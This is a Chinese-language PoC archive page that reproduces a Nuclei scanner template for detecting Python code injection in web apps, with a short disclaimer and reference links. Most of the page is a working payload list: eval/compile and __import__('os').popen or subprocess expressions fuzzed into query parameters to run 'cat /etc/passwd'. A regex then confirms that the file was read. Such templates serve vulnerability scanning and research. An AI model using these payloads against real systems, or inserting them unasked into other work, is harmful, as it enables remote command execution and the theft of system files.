---
title: 'python-code-injection: Python Code Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: python code injection
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/cmdi/python-code-injection.yaml
biupoc_url: https://poc.biu.life/ti/vA_oJ06QoDzzYpr27M5jyDONQetn7ExlkSNyLkBcTmqOYURgpUtRjDJu43gRb4ZqFRodBYgZ5QlN
references:
- https://snyk.io/blog/code-injection-python-prevention-examples/
- https://semgrep.dev/docs/cheat-sheets/python-code-injection
- https://portswigger.net/kb/issues/00100f10_python-code-injection
- https://github.com/sethsec/PyCodeInjection
- https://sethsec.blogspot.com/2016/11/exploiting-python-code-injection-in-web.html
- https://www.stackhawk.com/blog/command-injection-python/
- https://www.doyler.net/security-not-included/exploiting-python-code-injection
- https://blog.devgenius.io/what-is-code-injection-in-python-f3608c58809e
- https://semgrep.dev/docs/cheat-sheets/python-command-injection
- https://www.invicti.com/web-application-vulnerabilities/code-evaluation-python
---

# python-code-injection: Python Code Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vA_oJ06QoDzzYpr27M5jyDONQetn7ExlkSNyLkBcTmqOYURgpUtRjDJu43gRb4ZqFRodBYgZ5QlN) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：python code injection
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: python-code-injection

info:
  name: Python Code Injection
  author: ritikchaddha
  severity: high
  tags: python,dast,injection,cmdi,vuln

variables:
  Command: "cat /etc/passwd"

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - eval(compile("""for x in range(1):\\n import os\\n os.popen(r'{{Command}}').read()""",'','single'))
        # without loop, one expression
        - eval(compile("""__import__('os').popen(r'{{Command}}').read()""",'','single'))
        # without loop, one expression
        - eval(compile("""__import__('subprocess').check_output(r'{{Command}}',shell=True)""",'','single'))
        # without compile
        - __import__('os').popen('{{Command}}').read()
        # multiple expressions, separated by commas
        - str("-"*50),__import__('os').popen('{{Command}}').read()
        # multiple statements, separated by semicolons
        - eval(compile("""__import__('os').popen(r'{{Command}}').read();import time;time.sleep(2)""",'','single'))
        - eval(compile("""__import__('subprocess').check_output(r'{{Command}}',shell=True);import time;time.sleep(2)""",'','single'))
        # with `for` loop technique, without global __import__ using subprocess.popen
        - eval(compile("""for x in range(1):\n import os\n os.popen(r'{{Command}}').read()""",'','single'))
        - eval(compile("""for x in range(1):\n import subprocess\n subprocess.Popen(r'{{Command}}',shell=True, stdout=subprocess.PIPE).stdout.read()""",'','single'))
        - eval(compile("""for x in range(1):\n import subprocess\n subprocess.check_output(r'{{Command}}',shell=True)""",'','single'))

    fuzzing:
      - part: query
        type: replace
        fuzz:
          - "{{injection}}"

    stop-at-first-match: true
    matchers:
      - type: regex
        part: body
        regex:
          - 'root:.*:0:0:'
# digest: 4b0a00483046022100d20dead9d43184682b9162961ee82df8d0c89d9dcb2b219668c1f607b37c6a6f022100cddb28a5648ce05e0666ef2b25997ab11ea7c2dde5d78d7bb8245fb67e73ec39:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_python-code-injection-python-code-injection.yaml`](../../pocs/2025/2025_python-code-injection-python-code-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/cmdi/python-code-injection.yaml
- https://snyk.io/blog/code-injection-python-prevention-examples/
- https://semgrep.dev/docs/cheat-sheets/python-code-injection
- https://portswigger.net/kb/issues/00100f10_python-code-injection
- https://github.com/sethsec/PyCodeInjection
- https://sethsec.blogspot.com/2016/11/exploiting-python-code-injection-in-web.html
- https://www.stackhawk.com/blog/command-injection-python/
- https://www.doyler.net/security-not-included/exploiting-python-code-injection
- https://blog.devgenius.io/what-is-code-injection-in-python-f3608c58809e
- https://semgrep.dev/docs/cheat-sheets/python-command-injection
- https://www.invicti.com/web-application-vulnerabilities/code-evaluation-python
